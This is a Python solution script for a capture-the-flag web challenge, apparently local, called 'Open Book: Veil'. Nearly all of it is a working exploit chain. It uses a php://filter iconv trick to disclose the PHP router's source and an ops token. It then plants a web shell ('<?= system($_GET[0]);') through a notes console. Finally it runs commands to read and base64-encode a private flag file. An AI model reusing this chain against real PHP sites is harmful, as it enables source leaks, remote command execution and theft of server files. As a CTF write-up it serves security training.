#!/usr/bin/env python3
"""Solution for web-open-book-veil ("Open Book: Veil").

Three stages, all in the same router:

 1. source disclosure. The router includes `$page . '.php'` and only blocks the
    obvious strings, so `convert.iconv` still reaches any file: reading index
    through UTF-16 neutralises the response filter *and* shows the ops token.
 2. the notes console. It strips `<?php` and `?>` from the body but not the
    always-available `<?=` short echo tag, so the note we write is live PHP.
    Notes are stored outside the document root, so only the router runs it.
 3. the flag. /var/www/private/flag has no extension, so the router can never
    reach it (`.php` gets appended) - but our note can read it. The response
    filter rewrites the flag on the way out, so the command base64-encodes it.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8082]
"""
import argparse
import base64
import json
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
TOKEN_RE = re.compile(r"OPS_TOKEN\s*=\s*'([0-9a-f]{16,64})'")


def get(url: str) -> bytes:
    try:
        with urllib.request.urlopen(url, timeout=10) as r:
            return r.read()
    except urllib.error.HTTPError as e:
        return e.read()


def decode_any(raw: bytes) -> str:
    for enc in ("utf-16", "utf-16-be", "utf-16-le", "utf-8", "latin-1"):
        try:
            return raw.decode(enc)
        except UnicodeDecodeError:
            continue
    return raw.decode("latin-1")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8082")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    # --- 1. read the router's own source, token included ------------------
    page = "php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/html/index"
    src = decode_any(get(f"{base}/?page={urllib.parse.quote(page, safe='')}"))
    m = TOKEN_RE.search(src)
    if not m:
        print("[-] could not read the source / token")
        return 1
    token = m.group(1)
    print(f"[+] ops token: {token}")

    # --- 2. write a note that is live PHP ---------------------------------
    body = urllib.parse.urlencode({
        "token": token,
        "body": "<?= system($_GET[0]);",
    }).encode()
    req = urllib.request.Request(f"{base}/?action=save", data=body, method="POST")
    with urllib.request.urlopen(req, timeout=10) as r:
        note = json.loads(r.read())["note"]
    print(f"[+] note written: /var/www/notes/{note}.php")

    # --- 3. run a command through the note, base64 to dodge the filter ----
    cmd = "base64 /var/www/private/flag"
    q = urllib.parse.urlencode({"page": f"/var/www/notes/{note}", "0": cmd})
    raw = get(f"{base}/?{q}")
    text = raw.decode("latin-1").strip().splitlines()
    for line in text:
        line = line.strip()
        if not line:
            continue
        try:
            plain = base64.b64decode(line, validate=True).decode()
        except Exception:
            continue
        m = FLAG_RE.search(plain)
        if m:
            print("[+] decoded from the command output")
            print(m.group(0))
            print(m.group(0))
            return 0

    print("[-] no flag recovered")
    print(raw[:400])
    return 1


if __name__ == "__main__":
    sys.exit(main())
